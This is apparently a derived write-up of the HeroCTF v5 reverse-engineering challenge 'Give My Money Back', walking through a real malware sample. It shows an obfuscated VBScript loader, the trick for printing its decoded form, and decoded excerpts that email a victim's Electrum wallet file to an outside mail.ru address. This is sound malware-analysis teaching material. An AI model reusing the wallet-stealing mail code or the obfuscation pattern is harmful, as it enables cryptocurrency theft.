# Give My Money Back

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-3E5183A9C131BB78`
> Repository: HeroCTF/HeroCTF_v5
> Original path: Reverse/GiveMyMoneyBack/README.md
> Source: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Reverse/GiveMyMoneyBack/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: reverse_engineering

**Category:** `reverse_engineering`
**Subcategory:** `obfuscation`
**Platform:** HeroCTF V 5
**Difficulty:** 

## Description

Joel sat at his desk, staring at the computer screen in front of her. She had just received a strange email from an unknown sender. Joel was intrigued. She hesitated for a moment, wondering if she should open the email or not. But her curiosity got the best of her, and she clicked on the message. Your goal is to help Joel find out who stole her money! Warning : The attached archive contains real malware, do not run it on your machine! Archive password: <REDACTED_SECRET> The flag corresponds to the email used for the exfiltration and the name of the last exfiltrated file, e.g. <REDACTED_FLAG>. Format : <REDACTED_FLAG> Author : xanhacks

## Concept

Joel sat at his desk, staring at the computer screen in front of her. She had just received a strange email from an unknown sender. Joel was intrigued. She hesitated for a moment, wondering if she should open the email or not. But her curiosity got the best of her, and she clicked on the message. Your goal is to help Joel find out who stole her money! Warning : The attached archive contains real malware, do not run it on your machine! Archive password: <REDACTED_SECRET> The flag corresponds to the email used for the exfiltration and the name of the last exfiltrated file, e.g. <REDACTED_FLAG>. Format : <REDACTED_FLAG> Author : xanhacks

## Objective

Reproduce the documented solution for Give My Money Back and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Write Up

## Tools

file

## Phases

### analysis: Write Up

The ZIP archive contains another CAB (Microsoft Cabinet archive) archive. You can extract the CAB archive using 7z or WinRAR. This archive contains two files : description.txt : Useless file that contains text. image.png.vbs : Obfuscated VBScript file. Here is the content of the VBScript file : You can replace the line eval(eXecUTe(fwwCltiieslkzggUCrJIaeUtjBmPvvGZwJNHoLFsp)) by Wscript.Echo (fwwCltiieslkzggUCrJIaeUtjBmPvvGZwJNHoLFsp) to print the unobfuscated file. The script exfiltrates several

```bash
7z -pinfected x GiveMyMoneyBack.zip
[...]
file edf576f75abda49a095ab28d8a822360387446ff3254544ae19c991a33125feb
edf576f75abda49a095ab28d8a822360387446ff3254544ae19c991a33125feb: Microsoft Cabinet archive data, many, 15058 bytes, 2 files, at 0x2c +A "description.txt" +A "image.png.vbs", ID 2849, number 1, 9 datablocks, 0x1203 compression
```

**Expected:** dIM jJkmPKZNvhSgPGmVLdvBVgOimreRTqiaEDiOcfNqy, AxEjAhgOVVhnXPrQQdPpAItXlqhuIRHOuDWWhvoyp, FwwcltIiESLKzggUCrjiaEUtjbmpvvGzwJNhoLFSp
Sub FncTqZirWltYCeayCzqdIRdKqrIzaKWRIZbSCprXS
[...]
axEjahGoVVhnxPRQQDPPaiTXLQhUIRhouDwwHvOyp = splIt(jjkMPKzNVhSgpGmvLdVBVGOimrerTQIaeDiocFNQY, chr(eVaL(75684/1802)))
for each MqNbrDAQjYRIwUnepBXnOsmlQlLuaaeTTwAchSFjz In AxEjahGovVHNxprqQdPPAITXLqhuiRHOuDwwhVOyP
FWwCltIiEsLkZgGUCRjiAEuTJbMpVVgZwJNhOLFSp = fwWCLtIieslKZgGUcrjIaEUTJBmPvvgZwjNHoLfSp & Chr(eVaL(MqnBrdaqjYRIwUnEPBxnoSMlqLluAaeTtwAchSFJz))
NEXT
lxtvaQuFKFKhmxjWgYFOSFuWJcYbTRdpUPuDAdnmD
end SUb
SUb LXTvAQufKFkHMxJwGYFOsFUwJcYBTRDPuPUdadnmD
eval(eXecUTe(fwwCltiieslkzggUCrJIaeUtjBmPvvGZwJNHoLFsp))
enD sUB
FnCtqZiRWLtyCeayCzQdIrDKqrIZAkwRIzBsCpRXs
...
> cscript image.png.vbs
[...]
Set Flds=iConf.Fields
Flds.Item("http://schemas.microsoft.com/cdo/configuration/sendusername")    = "bmwqia84@mail.ru"
[...]
iMsg.AddAttachment "C:\Users\" & strUserName & "\AppData\Roaming\Electrum\wallets\default_wallet"
iMsg.Send
[...]

## Source

- Repository: `HeroCTF/HeroCTF_v5`
- Path: `Reverse/GiveMyMoneyBack/README.md`
- Commit: `2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0`
- URL: https://github.com/HeroCTF/HeroCTF_v5/blob/2c5d2d263493f4c2ddc581f9eb4c5e8ac1ff4af0/Reverse/GiveMyMoneyBack/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
